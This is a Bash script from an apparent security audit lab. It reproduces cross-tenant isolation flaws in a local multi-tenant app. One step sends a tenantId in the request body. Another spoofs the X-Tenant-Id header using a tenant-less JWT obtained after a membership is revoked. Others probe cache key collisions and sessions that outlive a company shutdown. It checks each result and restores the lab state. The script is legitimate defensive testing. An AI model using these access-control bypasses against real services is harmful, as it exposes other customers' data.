#!/usr/bin/env bash
# Lab 1: ataques cross-tenant reproducibles. Uso: ./lab1-isolation.sh [ds007|all]
set -euo pipefail

cd "$(dirname "$0")/../.."
source .security-env
: "${LAB_PASS:?Falta LAB_PASS en .security-env; corre seed.sh}"

# Decodifica los claims relevantes de un JWT (sin verificar firma: solo lectura).
claims() {
  python3 -c 'import sys,base64,json; p=sys.argv[1].split(".")[1]; p+="="*(-len(p)%4); c=json.loads(base64.urlsafe_b64decode(p)); print(json.dumps({k:c.get(k) for k in ("tenantId","role","plan")}))' "$1"
}

# El access token dura 15 min: si expiró, re-siembra (login) antes de atacar.
# Un 401 por token vencido NO es evidencia de control de acceso.
if [ "$(curl -s -o /dev/null -w '%{http_code}' "$GW/core/productos?tenantId=$TENANT_A" -H "Authorization: Bearer $TOKEN_A")" = "401" ]; then
  echo "(token expirado, renovando vía seed.sh...)"
  ./security/repro/seed.sh >/dev/null
  source .security-env
fi

ds001() {
  echo "== DS-001a: A intenta leer el patrimonio de B via @PathVariable =="
  curl -s -w "\nHTTP %{http_code}\n" "$GW/core/patrimonio/$TENANT_B" \
    -H "Authorization: Bearer $TOKEN_A"

  echo "== DS-001b: A intenta crear un producto EN B via body (create no recibe tenantId como param) =="
  local ghost='Producto Fantasma creado por A' stale
  # Borra los artefactos de auditorias previas para que el ataque sea repetible.
  for par in "$TENANT_A:$TOKEN_A" "$TENANT_B:$TOKEN_B"; do
    local t=${par%%:*} tok=${par#*:}
    stale=$(curl -s "$GW/core/productos?tenantId=$t" -H "Authorization: Bearer $tok" \
      | jq -r --arg n "$ghost" '[.[] | select(.name == $n)][0].id // empty')
    if [ -n "$stale" ]; then
      curl -s -o /dev/null -X DELETE "$GW/core/productos/$stale?tenantId=$t" \
        -H "Authorization: Bearer $tok"
    fi
  done

  curl -s -w "\nHTTP %{http_code}\n" -X POST "$GW/core/productos" \
    -H "Authorization: Bearer $TOKEN_A" -H 'Content-Type: application/json' \
    -d "{\"tenantId\":\"$TENANT_B\",\"name\":\"$ghost\"}"
  echo "-- productos que ve B ahora (no debe aparecer el fantasma):"
  local productos_b
  productos_b=$(curl -s "$GW/core/productos?tenantId=$TENANT_B" -H "Authorization: Bearer $TOKEN_B")
  jq -c '[.[].name]' <<<"$productos_b"
  if jq -e --arg n "$ghost" 'any(.[]; .name == $n)' <<<"$productos_b" >/dev/null; then
    echo "   FAIL: el producto creado por A aparecio en B"
  else
    echo "   OK: el tenantId del body fue ignorado; el producto quedo en A"
  fi
}

ds002() {
  local email=user.c@audit-test.local user_c tenant_c resp_c token_c refresh_c tmp
  tmp=$(mktemp)

  echo "== DS-002: JWT sin tenant + X-Tenant-Id controlado por el cliente =="
  echo "0) Usuario C: se registra con empresa propia, luego se le revoca la membresia"

  # Registrar solo si no existe: /auth/register tiene rate limit por IP.
  user_c=$(docker compose exec -T postgres sh -c \
    "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -tAc \"SELECT id FROM auth.users WHERE email='$email'\"")
  if [ -z "$user_c" ]; then
    curl -s -X POST "$GW/auth/register" -H 'Content-Type: application/json' \
      -d "{\"name\":\"Usuario C\",\"email\":\"$email\",\"password\":\"$LAB_PASS\",\"companyName\":\"Empresa Audit C\",\"companySlug\":\"audit-c\"}" >/dev/null
    local vtoken
    vtoken=$(docker compose exec -T redis redis-cli --raw GET "temp-register:email:$email" | tr -d '"')
    curl -s -X POST "$GW/auth/verify-email" -H 'Content-Type: application/json' \
      -d "{\"email\":\"$email\",\"token\":\"$vtoken\"}" >/dev/null
    user_c=$(docker compose exec -T postgres sh -c \
      "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -tAc \"SELECT id FROM auth.users WHERE email='$email'\"")
  fi
  tenant_c=$(docker compose exec -T postgres sh -c \
    "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -tAc \"SELECT id FROM auth.tenants WHERE slug='audit-c'\"")

  # Estado inicial reproducible: C es OWNER de su empresa.
  docker compose exec -T postgres sh -c \
    "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -c \"INSERT INTO auth.user_tenants (user_id, tenant_id, role, is_active, accepted_at) VALUES ('$user_c','$tenant_c','OWNER',true,now()) ON CONFLICT (user_id, tenant_id) DO UPDATE SET is_active=true, role='OWNER';\"" >/dev/null

  resp_c=$(curl -s -X POST "$GW/auth/login" -H 'Content-Type: application/json' \
    -d "{\"email\":\"$email\",\"password\":\"$LAB_PASS\"}")
  token_c=$(jq -r '.data.accessToken' <<<"$resp_c")
  refresh_c=$(jq -r '.data.refreshToken' <<<"$resp_c")
  echo "   claims de C con membresia: $(claims "$token_c")"

  echo "1) Control: C (tenant C) pide B con header B -> el gateway PISA el header con el claim"
  curl -s -o "$tmp" -w "   HTTP %{http_code}  " "$GW/core/productos?tenantId=$TENANT_B" \
    -H "Authorization: Bearer $token_c" -H "X-Tenant-Id: $TENANT_B"
  cat "$tmp"; echo

  echo "2) Se revoca la membresia de C -> C queda sin empresa"
  docker compose exec -T postgres sh -c \
    "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -c \"DELETE FROM auth.user_tenants WHERE user_id='$user_c' AND tenant_id='$tenant_c';\"" >/dev/null

  echo "3) C refresca su sesion: sin membresias, el refresh emite un token SIN tenantId"
  resp_c=$(curl -s -X POST "$GW/auth/refresh" -H 'Content-Type: application/json' \
    -d "{\"refreshToken\":\"$refresh_c\"}")
  token_c=$(jq -r '.data.accessToken' <<<"$resp_c")
  echo "   activeTenant en la respuesta: $(jq -c '.data.activeTenant' <<<"$resp_c")"
  echo "   claims del token nuevo: $(claims "$token_c")"

  echo "4) Ataque: token SIN tenant + X-Tenant-Id: B + ?tenantId=B"
  local code
  code=$(curl -s -o "$tmp" -w '%{http_code}' "$GW/core/productos?tenantId=$TENANT_B" \
    -H "Authorization: Bearer $token_c" -H "X-Tenant-Id: $TENANT_B")
  echo "   HTTP $code -> $(jq -c '[.[].name]' "$tmp" 2>/dev/null || cat "$tmp")"

  echo "5) Ataque sin header: el core confia en el ?tenantId (el header ni siquiera hace falta)"
  code=$(curl -s -o "$tmp" -w '%{http_code}' "$GW/core/productos?tenantId=$TENANT_B" \
    -H "Authorization: Bearer $token_c")
  echo "   HTTP $code -> $(jq -c '[.[].name]' "$tmp" 2>/dev/null || cat "$tmp")"

  echo "6) Restaurando la membresia de C para la proxima corrida"
  docker compose exec -T postgres sh -c \
    "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -c \"INSERT INTO auth.user_tenants (user_id, tenant_id, role, is_active, accepted_at) VALUES ('$user_c','$tenant_c','OWNER',true,now()) ON CONFLICT (user_id, tenant_id) DO UPDATE SET is_active=true, role='OWNER';\"" >/dev/null
  rm -f "$tmp"
}

ds003() {
  local id
  id=$(curl -s "$GW/core/productos?tenantId=$TENANT_B" -H "Authorization: Bearer $TOKEN_B" \
    | jq -r '.[0].id // empty')
  if [ -z "$id" ]; then
    # El producto se crea legitimamente con el token de B; el ataque no depende del artefacto de DS-001.
    id=$(curl -s -X POST "$GW/core/productos" \
      -H "Authorization: Bearer $TOKEN_B" -H 'Content-Type: application/json' \
      -d '{"name":"Producto Cache B","sku":"CACHE-B-001"}' | jq -r '.id')
  fi

  echo "== DS-003: @Cacheable(key=\"#id\") sin tenant (latente: cache deshabilitada) =="
  echo "1) B calienta la cache: GET productos/$id?tenantId=<B>"
  curl -s -o /dev/null -w "   HTTP %{http_code}\n" \
    "$GW/core/productos/$id?tenantId=$TENANT_B" -H "Authorization: Bearer $TOKEN_B"

  echo "2) A pide el MISMO id con SU tenant (cache caliente):"
  curl -s -w "\n   HTTP %{http_code}\n" \
    "$GW/core/productos/$id?tenantId=$TENANT_A" -H "Authorization: Bearer $TOKEN_A"

  echo "3) Control (UUID inexistente, cache fria): el check de tenant si existe"
  curl -s -o /dev/null -w "   HTTP %{http_code}\n" \
    "$GW/core/productos/00000000-0000-0000-0000-000000000000?tenantId=$TENANT_A" \
    -H "Authorization: Bearer $TOKEN_A"

  echo "4) Claves en Redis DB1 (core): si esta vacio, la cache nunca escribio"
  docker compose exec -T redis redis-cli -n 1 --raw KEYS '*'
}

ds005() {
  echo "== DS-005: suspender la empresa no corta las sesiones =="
  local login_b refresh_b token_b
  login_b=$(curl -s -X POST "$GW/auth/login" -H 'Content-Type: application/json' \
    -d "{\"email\":\"owner.b@audit-test.local\",\"password\":\"$LAB_PASS\"}")
  refresh_b=$(jq -r '.data.refreshToken' <<<"$login_b")
  token_b=$(jq -r '.data.accessToken' <<<"$login_b")

  echo "1) Baseline: B opera con normalidad"
  curl -s -o /dev/null -w "   GET productos B: HTTP %{http_code}\n" \
    "$GW/core/productos?tenantId=$TENANT_B" -H "Authorization: Bearer $token_b"

  echo "2) OWNER de B hace shutdown de su propia empresa"
  curl -s -o /dev/null -w "   shutdown: HTTP %{http_code}\n" -X DELETE \
    "$GW/tenants/$TENANT_B" -H "Authorization: Bearer $token_b"

  echo "3) El MISMO access token sigue operando tras el shutdown (200 = no revocado, vive <=15 min)"
  curl -s -o /dev/null -w "   GET productos B: HTTP %{http_code}\n" \
    "$GW/core/productos?tenantId=$TENANT_B" -H "Authorization: Bearer $token_b"

  echo "4) El refresh de la empresa suspendida debe ser rechazado"
  local resp_refresh code_refresh
  resp_refresh=$(curl -s -w "\n%{http_code}" -X POST "$GW/auth/refresh" -H 'Content-Type: application/json' \
    -d "{\"refreshToken\":\"$refresh_b\"}")
  code_refresh=$(tail -n1 <<<"$resp_refresh")
  resp_refresh=$(sed '$d' <<<"$resp_refresh")
  if [ "$code_refresh" = "200" ]; then
    echo "   FAIL: refresh emitio un token nuevo: $(claims "$(jq -r '.data.accessToken' <<<"$resp_refresh")")"
  else
    echo "   OK: refresh rechazado con HTTP $code_refresh -> $(jq -c '{codigo,message}' <<<"$resp_refresh" 2>/dev/null || echo "$resp_refresh")"
  fi

  echo "5) Restaurando B para no romper los demas labs"
  docker compose exec -T postgres sh -c \
    "psql -U \$POSTGRES_USER -d \$POSTGRES_DB -c \"UPDATE auth.tenants SET is_active = true WHERE id = '$TENANT_B';\"" >/dev/null
  echo "   B reactivada"
}

ds007() {
  echo "== DS-007: OWNER de A dispara el reporte de su empresa (period 2026-11, dryRun) =="
  curl -s -w "\nHTTP %{http_code}\n" -X POST \
    "$GW/core/reportes/monthly?period=2026-11&dryRun=true" \
    -H "Authorization: Bearer $TOKEN_A"
  echo "-- scheduler: solo debe haber procesado el tenant de A"
  docker compose logs --since 1m core-service 2>&1 | grep "Monthly report run" | tail -5
  echo "-- alcance real de findOwners() (owners de TODOS los tenants):"
  docker compose exec -T postgres sh -c \
    'psql -U "$POSTGRES_USER" -d "$POSTGRES_DB" -tAc "SELECT ut.tenant_id, u.email FROM auth.user_tenants ut JOIN auth.users u ON u.id = ut.user_id JOIN auth.tenants t ON t.id = ut.tenant_id WHERE ut.role = '"'"'OWNER'"'"' AND ut.is_active AND u.is_active AND t.is_active ORDER BY u.email;"'
}

case "${1:-all}" in
  ds001) ds001 ;;
  ds002) ds002 ;;
  ds003) ds003 ;;
  ds005) ds005 ;;
  ds007) ds007 ;;
  all) ds001; ds002; ds003; ds005; ds007 ;;
  *) echo "Caso no implementado: $1"; exit 1 ;;
esac
